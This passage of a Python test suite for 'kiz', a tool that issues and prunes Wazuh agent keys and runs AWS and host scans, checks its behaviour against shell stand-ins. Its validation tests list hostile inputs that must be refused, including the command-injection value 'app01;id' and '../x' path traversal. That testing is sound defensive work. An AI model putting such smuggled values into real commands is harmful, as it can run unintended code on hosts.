        self.assertNotIn("manage_agents -r", self.calls())
        self.assertNotIn("manage_agents -a", self.calls())
        self.assertEqual(self.agents()["app01"], ("001", "cd" * 32))
        self.assertIn("whose key kiz did not make", r.stderr)
        # kiz's own, or none: the key as without it
        (self.st / "keys").write_text("")
        r = self.run_it("--print", "wazuh", "app01", "--keep-others")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(self.decoded(r.stdout).endswith(self.agents()["app01"][1]))

    def test_while_enrollment_may_still_be_open_no_registration_is_removed(self):
        # kiz server has this code but ./kiz update has not run yet (or kiz cannot tell): a registration removed now
        # would enroll again at once through 1515, and the new one would fail on the name
        for why, env, fix in (("published", {"PORT_1515": "0.0.0.0:1515"}, "./kiz update"),
                              ("settings", {"OSSEC_CONF": "<ossec_config>\\n  <auth>\\n  </auth>\\n</ossec_config>\\n"},
                               "./kiz update"),
                              ("not answered", {"PORT_FAIL": "1"}, "./kiz status"),
                              ("settings not answered", {"CLOSED_FAIL": "1"}, "./kiz status")):
            with self.subTest(why=why):
                (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
                (self.st / "next").write_text("2")
                (self.st / "calls").unlink(missing_ok=True)
                r = self.run_it("--print", "wazuh", "app01", **env)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(r.stdout, "")
                self.assertNotIn("manage_agents -r", self.calls())
                self.assertNotIn("manage_agents -a", self.calls())
                self.assertEqual(self.agents()["app01"], ("001", "cd" * 32))
                self.assertIn("nothing was changed", r.stderr)
                self.assertIn(f"      {fix}\n", r.stderr)
                self.assertIn("on kiz server", r.stderr)          # the user may read this on a PC (./kiz agent-key --copy)

    def test_a_new_name_needs_no_closed_enrollment_check(self):
        # nothing to remove: adding is safe either way
        r = self.run_it("--print", "wazuh", "app09", PORT_1515="0.0.0.0:1515")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_a_record_of_another_name_is_not_kiz_s_agent(self):
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        (self.st / "next").write_text("2")
        self.record("001", "app02", "cd" * 32)
        self.assertEqual(self.run_it("--print", "wazuh", "app01").returncode, 0)
        self.assertIn("manage_agents -r 001", self.calls())

    def test_a_record_of_another_key_under_the_same_id_and_name_is_not_kiz_s_agent(self):
        # records outlive agents, and Wazuh may give the top ID again: someone enrolled app01 again through 1515
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        (self.st / "next").write_text("2")
        self.record("001", "app01", "ef" * 32)
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("manage_agents -r 001", self.calls())
        self.assertEqual(self.agents()["app01"][0], "002")

    def test_every_registration_of_the_name_kiz_did_not_make_is_removed(self):
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n" + "004 app01 " + "ef" * 32 + "\n")
        (self.st / "next").write_text("5")
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("manage_agents -r 001", self.calls())
        self.assertIn("manage_agents -r 004", self.calls())
        self.assertEqual(self.agents()["app01"][0], "005")
        self.assertNotIn("screen", r.stderr)

    def test_kiz_s_own_agent_is_kept_and_the_other_registrations_of_its_name_removed(self):
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n" + "004 app01 " + "ef" * 32 + "\n")
        self.record("004", "app01", "ef" * 32)
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("manage_agents -r 001", self.calls())
        self.assertNotIn("manage_agents -r 004", self.calls())
        self.assertNotIn("manage_agents -a", self.calls())
        self.assertEqual(self.decoded(r.stdout), "004 app01 any " + "ef" * 32)

    def test_a_registration_bound_to_an_address_is_removed_too(self):
        # a registration of the name kiz did not make may hold an address instead of "any": still not kiz's
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + " 10.0.0.9\n")
        (self.st / "next").write_text("2")
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("manage_agents -r 001", self.calls())
        self.assertEqual(self.decoded(r.stdout), "002 app01 any " + self.agents()["app01"][1])

    def test_keyed_says_whether_kiz_made_the_registrations_of_a_name_and_changes_nothing(self):
        # what ./kiz scan <host> asks: an agent that connects with a key kiz did not make needs its line again
        one, two = "001 app01 " + "cd" * 32 + "\n", "004 app01 " + "ef" * 32 + "\n"
        cases = (("", None, "none"),
                 (one, ("001", "cd" * 32), "kiz"),
                 (one, None, "other"),
                 (one, ("001", "ef" * 32), "other"),           # a record of another key under that ID
                 (one + two, ("001", "cd" * 32), "other"))     # kiz's, and one registered through 1515
        for keys, recorded, want in cases:
            with self.subTest(keys=keys, recorded=recorded):
                (self.st / "keys").write_text(keys)
                shutil.rmtree(self.st / "kiz-keyed", ignore_errors=True)
                (self.st / "calls").unlink(missing_ok=True)
                if recorded:
                    self.record(recorded[0], "app01", recorded[1])
                r = self.run_it("keyed", "wazuh", "app01")
                self.assertEqual((r.returncode, r.stdout), (0, want + "\n"), r.stderr)
                self.assertEqual((self.st / "keys").read_text(), keys)
                self.assertNotIn("manage_agents -a", self.calls())
                self.assertNotIn("manage_agents -r", self.calls())

    def test_keyed_says_nothing_when_the_manager_does_not_answer(self):
        r = self.run_it("keyed", "wazuh", "app01", MANAGER_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(r.stdout, "")

    def test_two_agents_kiz_made_under_one_name_stop_as_a_kiz_bug(self):
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n" + "004 app01 " + "ef" * 32 + "\n")
        self.record("001", "app01", "cd" * 32)
        self.record("004", "app01", "ef" * 32)
        r = self.run_it("--print", "wazuh", "app01")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(r.stdout, "")
        self.assertIn("IDs 001 004", r.stderr)
        self.assertIn("kiz bug", r.stderr)
        self.assertNotIn("screen", r.stderr)                                       # no step in Wazuh's own screen
        self.assertNotIn("manage_agents -r", self.calls())
        self.assertNotIn("manage_agents -a", self.calls())

    def test_a_failed_add_after_the_old_registration_went_says_so_and_what_to_run(self):
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        r = self.run_it("--print", "wazuh", "app01", ADD_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("the old registration of app01 (ID 001) is gone", r.stderr)
        self.assertIn("./kiz agent-key --copy wazuh app01", r.stderr)              # the same command makes it
        self.assertIn("./kiz status", r.stderr)

    def test_the_record_is_for_root_and_wazuh_only_and_no_temporary_file_is_left(self):
        self.assertEqual(self.run_it("--print", "wazuh", "app01").returncode, 0)
        self.assertEqual((self.st / "kiz-keyed" / "001").stat().st_mode & 0o777, 0o640)
        self.assertEqual((self.st / "kiz-keyed").stat().st_mode & 0o777, 0o750)
        self.assertEqual([x.name for x in (self.st / "kiz-keyed").iterdir()], ["001"])

    def test_a_name_wazuh_or_the_line_cannot_take_is_refused_before_kiz_server_is_asked(self):
        for bad in ("ec2-user@app01", "-n", "a", "a" * 129, "app 01", "app01;id", ""):
            with self.subTest(bad=bad):
                r = self.run_it("--print", "wazuh", bad)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual((r.stdout, self.calls()), ("", ""))
        self.assertIn("~/.ssh/config", self.run_it("--print", "wazuh", "ec2-user@app01").stderr)
        self.assertEqual(self.run_it("--print", "wazuh", "a" * 128).returncode, 0)

    def test_the_key_is_never_printed_to_a_terminal(self):
        import pty
        main, sub = pty.openpty()
        r = subprocess.run([str(self.root / "scripts" / "agent-key.sh"), "--print", "wazuh", "app01"], stdout=sub,
                           stderr=subprocess.PIPE, text=True, cwd=tempfile.gettempdir(), timeout=30)
        os.close(sub)
        os.close(main)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz agent-key --copy wazuh app01", r.stderr)
        self.assertEqual(self.calls(), "")

    def test_only_the_key_is_printed_and_it_is_said_nowhere_else(self):
        r = self.run_it("--print", "wazuh", "app01")
        _, hexkey = self.agents()["app01"]
        self.assertEqual(len(r.stdout.splitlines()), 1)
        self.assertNotIn(hexkey, r.stderr)
        self.assertNotIn(r.stdout.strip(), r.stderr + self.calls())                 # not in any argument either

    def test_a_key_of_another_shape_is_not_handed_out(self):
        for bad in ("cd" * 31, "CD" * 32, "cd" * 32 + " extra"):
            with self.subTest(bad=bad):
                r = self.run_it("--print", "wazuh", "app01", BAD_KEY=bad)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(r.stdout, "")
                self.assertNotIn(bad, r.stderr)

    def test_a_manager_that_does_not_answer_makes_and_removes_nothing(self):
        r = self.run_it("--print", "wazuh", "app01", MANAGER_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(r.stdout, "")
        self.assertNotIn("manage_agents", self.calls())
        self.assertIn("./kiz status", r.stderr)

    def test_copy_puts_the_agent_s_key_on_the_clipboard_and_never_shows_it(self):
        bin_ = Path(self.tmp.name) / "bin"
        bin_.mkdir()
        (bin_ / "clip.exe").write_text(f'#!/usr/bin/env bash\ncat > {bin_}/clipboard\n')
        (bin_ / "clip.exe").chmod(0o755)
        r = self.run_it("--copy", "wazuh", "app01", PATH=f"{bin_}:{os.environ['PATH']}")
        self.assertEqual(r.returncode, 0, r.stderr)
        key = (bin_ / "clipboard").read_text()
        self.assertEqual(self.decoded(key).split()[1], "app01")
        self.assertNotIn(key, r.stdout + r.stderr)
        self.assertIn("Wazuh key of app01", r.stdout)
        self.assertIn("Wazuh key:", r.stdout)                                      # where to paste it

    def test_from_a_pc_kiz_server_is_asked(self):
        (self.root / ".env").unlink()
        (self.root / "scripts" / "on-server.sh").write_text('#!/usr/bin/env bash\nprintf "%s\\n" "$*" > "$(dirname "$0")/../asked"\n'
                                                            'echo MDAxIGFwcDAxIGFueSBhYmFi\n')
        (self.root / "scripts" / "on-server.sh").chmod(0o755)
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual((r.returncode, r.stdout), (0, "MDAxIGFwcDAxIGFueSBhYmFi\n"), r.stderr)
        self.assertEqual((self.root / "asked").read_text(), "./kiz agent-key --print wazuh app01\n")
        self.assertEqual(self.calls(), "")



class AgentKeyPruneTest(unittest.TestCase):
    """scripts/agent-key.sh prune wazuh (./kiz update, on kiz server): once enrollment is closed, the registrations
    made through port 1515 before (no key from kiz) are removed, once. Later ones were added by a person: kiz only
    says so (docs/decisions.md, 3.; the user's decision of 2026-11-16)."""

    # the same kiz server and manager stand-ins (not a subclass: its tests start from no agents)
    run_it, agents, calls, record = (AgentKeyWazuhTest.run_it, AgentKeyWazuhTest.agents, AgentKeyWazuhTest.calls,
                                     AgentKeyWazuhTest.record)

    def setUp(self):
        AgentKeyWazuhTest.setUp(self)
        shutil.copy(REPO / "scripts" / "install-host-agent.sh", self.root / "scripts" / "install-host-agent.sh")
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\n" + ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS)
        (self.root / "config").mkdir()
        # kiz-server and app02 enrolled through 1515; app03 too, besides the one kiz made; _odd is no name kiz takes
        self.k = {i: f"{i:02x}" * 32 for i in range(1, 8)}
        (self.st / "keys").write_text("".join(f"{id_} {name} {self.k[n]}\n" for n, id_, name in (
            (1, "001", "kiz-server"), (2, "002", "app01"), (3, "003", "app02"), (4, "004", "app03"),
            (5, "005", "app03"), (6, "006", "_odd"))))
        (self.st / "next").write_text("7")
        self.record("002", "app01", self.k[2])
        self.record("004", "app03", self.k[4])

    def ids(self):
        return sorted(l.split()[0] for l in (self.st / "keys").read_text().splitlines())

    def test_the_registrations_from_before_are_removed_once_with_what_to_run_for_each(self):
        r = self.run_it("prune", "wazuh")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.ids(), ["002", "004"])                      # kiz's own stay
        self.assertIn("removed kiz-server (ID 001)", r.stderr)
        self.assertIn("WAZUH_AGENT_NAME=kiz-server", r.stderr)            # its line, run on kiz server
        self.assertIn("KIZ_AGENT_GZ=", r.stderr)                          # with the kiz agent
        self.assertIn("removed app02 (ID 003)", r.stderr)
        self.assertIn("      ./kiz scan app02\n", r.stderr)               # the target's line comes from a PC scan
        self.assertIn("removed app03 (ID 005)", r.stderr)
        self.assertIn("removed _odd (ID 006)", r.stderr)
        self.assertNotIn("./kiz scan _odd", r.stderr)                    # Wazuh took a name no line of kiz makes
        self.assertTrue((self.st / "kiz-keyed" / ".pruned").exists())
        for key in self.k.values():
            self.assertNotIn(key, r.stdout + r.stderr + self.calls())
        # done once: a second run removes nothing and says nothing
        (self.st / "calls").unlink()
        again = self.run_it("prune", "wazuh")
        self.assertEqual((again.returncode, again.stderr), (0, ""))
        self.assertNotIn("manage_agents -r", self.calls())

    def test_an_agent_kiz_makes_is_one_the_clean_up_keeps(self):
        # the record ./kiz agent-key writes and the clean-up's check must agree on the hash, or kiz removes its own
        self.assertEqual(self.run_it("--print", "wazuh", "app09").returncode, 0)
        r = self.run_it("prune", "wazuh")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("app09", self.agents())
        self.assertNotIn("app09", r.stderr)

    def test_without_flock_it_says_what_is_missing(self):
        bin_ = Path(self.tmp.name) / "noflock"
        bin_.mkdir()
        for tool in ("bash", "dirname", "mkdir", "cat", "sed", "grep", "awk", "tr", "head", "env", "printf"):
            if shutil.which(tool):
                (bin_ / tool).symlink_to(shutil.which(tool))
        r = self.run_it("prune", "wazuh", PATH=str(bin_))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("flock", r.stderr)
        self.assertNotIn("another ./kiz agent-key", r.stderr)

    def test_after_the_clean_up_a_registration_a_person_added_is_only_named(self):
        (self.st / "kiz-keyed" / ".pruned").write_text("")
        r = self.run_it("prune", "wazuh")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.ids()), 6)
        self.assertNotIn("manage_agents -r", self.calls())
        self.assertIn("app02 (ID 003) whose key kiz did not make", r.stderr)
        self.assertIn("added by a person, or one kiz could not note as its own", r.stderr)
        self.assertIn("      ./kiz scan app02\n", r.stderr)

    def test_nothing_is_removed_while_enrollment_may_still_be_open(self):
        # removed agents would enroll again at once through 1515, and pass as new
        for why, env in (("settings", {"OSSEC_CONF": "<ossec_config>\\n  <auth>\\n  </auth>\\n</ossec_config>\\n"}),
                         ("published", {"PORT_1515": "0.0.0.0:1515"}),
                         ("port not answered", {"PORT_FAIL": "1"}), ("port said nothing", {"PORT_1515": ""})):
            with self.subTest(why=why):
                r = self.run_it("prune", "wazuh", **env)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(len(self.ids()), 6)
                self.assertNotIn("manage_agents -r", self.calls())
                self.assertIn("still takes enrollment", r.stderr)
                self.assertFalse((self.st / "kiz-keyed" / ".pruned").exists())

    def test_a_record_kiz_cannot_read_stops_the_clean_up(self):
        # an unread record would make kiz's own agent look like one kiz did not key, and remove it
        (self.st / "kiz-keyed" / "002").chmod(0)
        self.addCleanup((self.st / "kiz-keyed" / "002").chmod, 0o640)
        r = self.run_it("prune", "wazuh")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(len(self.ids()), 6)
        self.assertNotIn("manage_agents -r", self.calls())
        self.assertFalse((self.st / "kiz-keyed" / ".pruned").exists())

    def test_a_manager_that_does_not_answer_removes_nothing(self):
        r = self.run_it("prune", "wazuh", MANAGER_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("manage_agents -r", self.calls())
        self.assertIn("./kiz status", r.stderr)

    def test_a_failed_removal_still_names_the_ones_removed_and_is_tried_again_next_time(self):
        r = self.run_it("prune", "wazuh", REMOVE_FAIL="003")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("removed kiz-server (ID 001)", r.stderr)
        self.assertIn("did not remove app02 (ID 003)", r.stderr)
        self.assertIn("removed _odd (ID 006)", r.stderr)                 # the rest go on
        self.assertFalse((self.st / "kiz-keyed" / ".pruned").exists())

    def test_two_registrations_kiz_made_under_one_name_are_left_as_a_kiz_bug(self):
        self.record("005", "app03", self.k[5])
        r = self.run_it("prune", "wazuh")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("app03", r.stderr)
        self.assertIn("kiz bug", r.stderr)
        self.assertIn("004", self.ids())
        self.assertIn("005", self.ids())
        self.assertNotIn("001", self.ids())                               # the others go on
        self.assertFalse((self.st / "kiz-keyed" / ".pruned").exists())

    def test_dry_run_names_what_would_be_removed_and_changes_nothing(self):
        r = self.run_it("prune", "wazuh", "--dry-run", OSSEC_CONF="")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.ids()), 6)
        self.assertNotIn("manage_agents -r", self.calls())
        for name in ("kiz-server (ID 001)", "app02 (ID 003)", "app03 (ID 005)", "_odd (ID 006)"):
            self.assertIn(name, r.stdout)
        self.assertNotIn("app01", r.stdout)
        self.assertFalse((self.st / "kiz-keyed" / ".pruned").exists())

    def test_it_waits_for_another_agent_key_and_stops_when_that_takes_too_long(self):
        # ./kiz agent-key adds an agent before it notes it as kiz's: a clean-up in between would remove it
        if shutil.which("flock") is None:
            missing(self, "flock", "install util-linux (Debian/Ubuntu: apt install util-linux; macOS: brew install util-linux)")
        lock = self.root / "config" / ".wazuh-agents.lock"
        holder = subprocess.Popen(["flock", str(lock), "sleep", "5"])
        self.addCleanup(holder.kill)
        time.sleep(0.3)
        for args in (("prune", "wazuh"), ("--print", "wazuh", "app09")):
            with self.subTest(args=args):
                r = self.run_it(*args, KIZ_LOCK_SECONDS="1")
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("another ./kiz agent-key", r.stderr)
                self.assertNotIn("manage_agents", self.calls())


    def test_keyed_waits_for_a_key_being_made_and_says_busy_rather_than_guess(self):
        # a key being made: the registration is added before kiz notes it as its own; read in between it looks like
        # a registration kiz did not key, and ./kiz scan would warn so
        if shutil.which("flock") is None:
            missing(self, "flock", "install util-linux (Debian/Ubuntu: apt install util-linux; macOS: brew install util-linux)")
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        lock = self.root / "config" / ".wazuh-agents.lock"
        lock.parent.mkdir(exist_ok=True)
        holder = subprocess.Popen(["flock", str(lock), "sleep", "5"])
        self.addCleanup(holder.kill)
        time.sleep(0.3)
        r = self.run_it("keyed", "wazuh", "app01", KIZ_KEYED_LOCK_SECONDS="1")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "busy"))
        holder.kill(); holder.wait()
        self.assertEqual(self.run_it("keyed", "wazuh", "app01").stdout.strip(), "other")

class ScanAwsTest(unittest.TestCase):
    """./kiz scan --aws <profile> [region...]: the regions given, else the profile's own. kiz server replaces only
    the regions sent (findings.merge_aws), so nothing is remembered here and kiz server is not asked."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "scan-aws.sh", self.root / "scripts" / "scan-aws.sh")
        copy_ui_lib(self.root)
        # kiz server stand-in: keeps the inventory sent
        (self.root / "scripts" / "on-server.sh").write_text(
            '#!/usr/bin/env bash\ncat > "$(dirname "$0")/../inventory.json"\n')
        (self.root / "scripts" / "on-server.sh").chmod(0o755)
        (self.root / "bin").mkdir()
        # aws stand-in: logs each call; empty lists; the profile's default region is us-east-1
        (self.root / "bin" / "aws").write_text(
            '#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "$(dirname "$0")/../aws.log"\n'
            '[[ -n "${FAIL_REGION:-}" && "$*" == *"--region $FAIL_REGION "* ]] && { echo "An error occurred" >&2; exit 254; }\n'
            'case "$*" in "configure get region"*) [[ -n "${NO_REGION:-}" ]] && exit 1; echo us-east-1 ;;'
            ' *" sts "*) echo 123456789012 ;; "ce "*) exit 1 ;; *) echo "[]" ;; esac\n')
        (self.root / "bin" / "aws").chmod(0o755)

    def scan(self, *args, **more):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "XDG_CACHE_HOME": self.tmp.name, **more}
        (self.root / "aws.log").unlink(missing_ok=True)
        return subprocess.run([str(self.root / "scripts" / "scan-aws.sh"), *args], capture_output=True, text=True,
                              env=env, cwd=self.tmp.name, timeout=60)

    def lambda_regions(self):
        return sorted(l.split("--region ")[1].split()[0] for l in (self.root / "aws.log").read_text().splitlines()
                      if "list-functions" in l)

    def test_the_regions_given_are_scanned_and_sent(self):
        r = self.scan("prod", "us-west-2", "ap-northeast-1", "us-west-2")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.lambda_regions(), ["ap-northeast-1", "us-west-2"])
        sent = json.loads((self.root / "inventory.json").read_text())
        self.assertEqual(sent["regions"], ["ap-northeast-1", "us-west-2"])
        self.assertNotIn("cost", sent)                                    # Cost Explorer did not answer here

    def test_without_regions_the_profiles_region_and_nothing_is_remembered(self):
        self.assertEqual(self.scan("prod", "ap-northeast-1").returncode, 0)
        r = self.scan("prod")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.lambda_regions(), ["us-east-1"])
        self.assertFalse((self.root / "config" / "scan-aws").exists())

    def test_an_option_is_no_region(self):
        for bad in ("-x", "--help"):
            with self.subTest(bad=bad):
                self.assertNotEqual(self.scan("prod", bad).returncode, 0)
                self.assertFalse((self.root / "aws.log").exists())

    def test_a_region_that_cannot_be_read_stops_and_nothing_is_sent(self):
        r = self.scan("prod", "eu-west-1", FAIL_REGION="eu-west-1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("eu-west-1", r.stderr)
        self.assertFalse((self.root / "inventory.json").exists())

    def test_a_profile_without_a_region_says_what_to_type(self):
        r = self.scan("prod", NO_REGION="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("      ./kiz scan --aws prod <region>\n", r.stderr)
        self.assertIn("<region>: ", r.stderr)

    def test_a_profile_name_that_is_not_plain_is_refused(self):
        # it goes to the aws command and names the results on kiz server
        for bad in ("../x", "a b", "-p"):
            with self.subTest(bad=bad):
                self.assertNotEqual(self.scan(bad).returncode, 0)


class RemoveTest(unittest.TestCase):
    """./kiz remove <ssh-host> <folder> | kiz-server <folder> | --aws <profile> <region>: drops those results on
    kiz server, the only way they go (a scan replaces only what it read)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "remove.sh", self.root / "scripts" / "remove.sh")
        copy_ui_lib(self.root)
        # kiz server stand-in: logs what it was asked
        (self.root / "scripts" / "on-server.sh").write_text(
            '#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "$(dirname "$0")/../server.log"\nexit "${CORE_RC:-0}"\n')
        (self.root / "scripts" / "on-server.sh").chmod(0o755)

    def remove(self, *args, **more):
        env = {**os.environ, **more}
        return subprocess.run([str(self.root / "scripts" / "remove.sh"), *args], capture_output=True, text=True,
                              env=env, cwd=self.tmp.name, timeout=30)

    def asked(self):
        log = self.root / "server.log"
        return log.read_text().splitlines() if log.exists() else []

    def test_each_form_asks_kiz_server_to_forget_that_part(self):
        for args, want in ((("app01", "/srv/a"), "./kiz core forget app01 --folder /srv/a"),
                           (("kiz-server", "/home/a/work"), "./kiz core forget kiz server --folder /home/a/work"),
                           (("--aws", "prod", "us-east-1"), "./kiz core forget prod --region us-east-1"),
                           (("app01", "/srv/a", "--secrets"), "./kiz core forget app01 --folder /srv/a --secrets")):
            with self.subTest(args=args):
                (self.root / "server.log").unlink(missing_ok=True)
                r = self.remove(*args)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(self.asked(), [want])

    def test_what_kiz_server_says_decides_the_exit_status(self):
        self.assertEqual(self.remove("app01", "/srv/c", CORE_RC="1").returncode, 1)

    def test_what_is_not_a_target_and_a_full_folder_is_refused_before_kiz_server_is_asked(self):
        for args in ((), ("app01",), ("app01", "srv/a"), ("app01", "-x"), ("app01;id", "/srv"), ("-o", "/srv"),
                     ("app01", "/srv", "/more"), ("app01", "/srv", "--secret"), ("--aws", "prod", "us-east-1", "--secrets"), ("--aws", "prod"), ("--aws", "prod", "../x"), ("--aws", "-p", "us-east-1")):
            with self.subTest(args=args):
                r = self.remove(*args)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("./kiz remove", r.stderr)
                self.assertEqual(self.asked(), [])


class ScanLocalTest(unittest.TestCase):
    """./kiz scan local <folder...>: the apps on kiz server itself, read in place (no SSH), then ingested here."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "scan-host.sh", self.root / "scripts" / "scan-host.sh")
        copy_ui_lib(self.root)
        # ./kiz scan-ingest stand-in: keep the bundle it receives
        # ... and kiz server's Wazuh and Zabbix lists (its own agents)
        (self.root / "kiz").write_text(
            '#!/usr/bin/env bash\n'
            '[[ "$1" == exec ]] && { [[ -n "${OWN_WAZUH-x}" ]] && echo "   ID: 001, Name: kiz-server, IP: any, ${OWN_WAZUH:-Active}"; exit 0; }\n'
            '[[ "$1 $2" == "core zabbix-hosts" ]] && { [[ -n "${OWN_ZABBIX-x}" ]] && printf "zabbix\\tkiz-server\\t%s\\n" "${OWN_ZABBIX:-available}"; '
            'echo "zabbix-hosts: complete"; exit 0; }\n'
            # the files config/kiz.toml skips ($SKIP; SKIP_FAIL=1: kiz-core does not answer)
            '[[ "$1 $2" == "core secrets-skip" ]] && { [[ -n "${SKIP_FAIL:-}" ]] && exit 1; printf "%b" "${SKIP:-}"; '
            'echo "secrets-skip: complete"; exit 0; }\n'
            'echo "$*" > ingest.args\ncat > bundle.tar\n')
        (self.root / "kiz").chmod(0o755)
        (self.root / "bin").mkdir()
        (self.root / "bin" / "ssh").write_text('#!/usr/bin/env bash\necho "$*" >> "$(dirname "$0")/../ssh.log"\nexit 255\n')
        (self.root / "bin" / "ssh").chmod(0o755)
        # Betterleaks runs in Docker: this stand-in logs the call and writes an empty report where asked
        (self.root / "bin" / "docker").write_text(
            '#!/usr/bin/env bash\n'
            'echo "$*" >> "$(dirname "$0")/../docker.log"\n'
            'args=("$@"); out=""; rp=""\n'
            'for ((i = 0; i < ${#args[@]}; i++)); do case "${args[i]}" in\n'
            '  type=bind,src=*,dst=/out) out="${args[i]#type=bind,src=}"; out="${out%,dst=/out}" ;;\n'
            '  --report-path) rp="${args[i+1]}" ;; esac; done\n'
            'if [[ -n "${DOCKER_FAIL:-}" ]]; then echo "pull access denied" >&2; exit 1; fi\n'
            'printf "[]" > "$out/${rp#/out/}"\n')
        (self.root / "bin" / "docker").chmod(0o755)
        (self.root / "versions.env").write_text("BETTERLEAKS_VERSION=1.9.0\n" + "BETTERLEAKS_IMAGE=ghcr.io/betterleaks/betterleaks:v1.9.0@sha256:" + "b" * 64 + "\n")
        (self.root / "config").mkdir()
        shutil.copy(REPO / "config" / "betterleaks.toml", self.root / "config" / "betterleaks.toml")
        # no kernel package (WSL2, containers): dpkg-query finds nothing and exits 1
        (self.root / "bin" / "dpkg-query").write_text("#!/usr/bin/env bash\nexit 1\n")
        (self.root / "bin" / "dpkg-query").chmod(0o755)
        self.apps = Path(self.tmp.name) / "ghq"
        for rel, files in {"github.com/a/kiz": ["package-lock.json", "main.js"],
                           "github.com/b/kiz": ["Gemfile.lock"],
                           "github.com/a/mono": ["package-lock.json"],
                           "github.com/a/mono/web": ["package-lock.json"],
                           "github.com/a/mono/node_modules/dep": ["package-lock.json"],
                           "github.com/a/py": ["uv.lock", ".env"],
                           "github.com/a/notes": ["README.md"]}.items():
            (self.apps / rel).mkdir(parents=True, exist_ok=True)
            for f in files:
                (self.apps / rel / f).write_text("x")

    def run_it(self, *args):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "KIZ_SCAN_SAMPLE_SECONDS": "0"}
        return subprocess.run([str(self.root / "scripts" / "scan-host.sh"), *args], capture_output=True, text=True,
                              errors="replace", env=env, cwd=self.tmp.name, timeout=60)   # folder names may not be UTF-8

    def bundle(self):
        out = Path(self.tmp.name) / "out"
        shutil.rmtree(out, ignore_errors=True)   # the last run's bundle only
        out.mkdir()
        subprocess.run(["tar", "-xf", str(self.root / "bundle.tar"), "-C", str(out)], check=True)
        return out

    def test_kiz_server_sends_the_files_its_own_os_is_told_by(self):
        # ./kiz scan kiz-server reads this machine's /etc in place, the same files a PC's scan sends of a target
        r = self.run_it("--local", "kiz server", str(self.apps))
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = self.bundle() / "rootfs" / "etc"
        here = {n for n in ("lsb-release", "debian_version", "system-release") if Path("/etc", n).is_file()}
        self.assertEqual({p.name for p in sent.iterdir()}, {"os-release"} | here)
        for n in here:
            self.assertEqual((sent / n).read_bytes(), Path("/etc", n).read_bytes()[:65536])
        self.assertFalse((self.root / "ssh.log").exists())

    def test_what_kiz_server_receives_from_itself_is_kept_with_the_scan(self):
        for wazuh, zabbix, want in (("Active", "available", {"wazuh": "active", "zabbix": "available", "wazuhId": "001"}),
                                    ("Disconnected", "unavailable", {"wazuh": "stopped", "zabbix": "stopped", "wazuhId": "001"}),
                                    ("Active", "unknown", {"wazuh": "active", "zabbix": "pending", "wazuhId": "001"}),
                                    ("", "", {"wazuh": "none", "zabbix": "none"})):     # neither registered
            with self.subTest(wazuh=wazuh, zabbix=zabbix):
                os.environ["OWN_WAZUH"], os.environ["OWN_ZABBIX"] = wazuh, zabbix
                try:
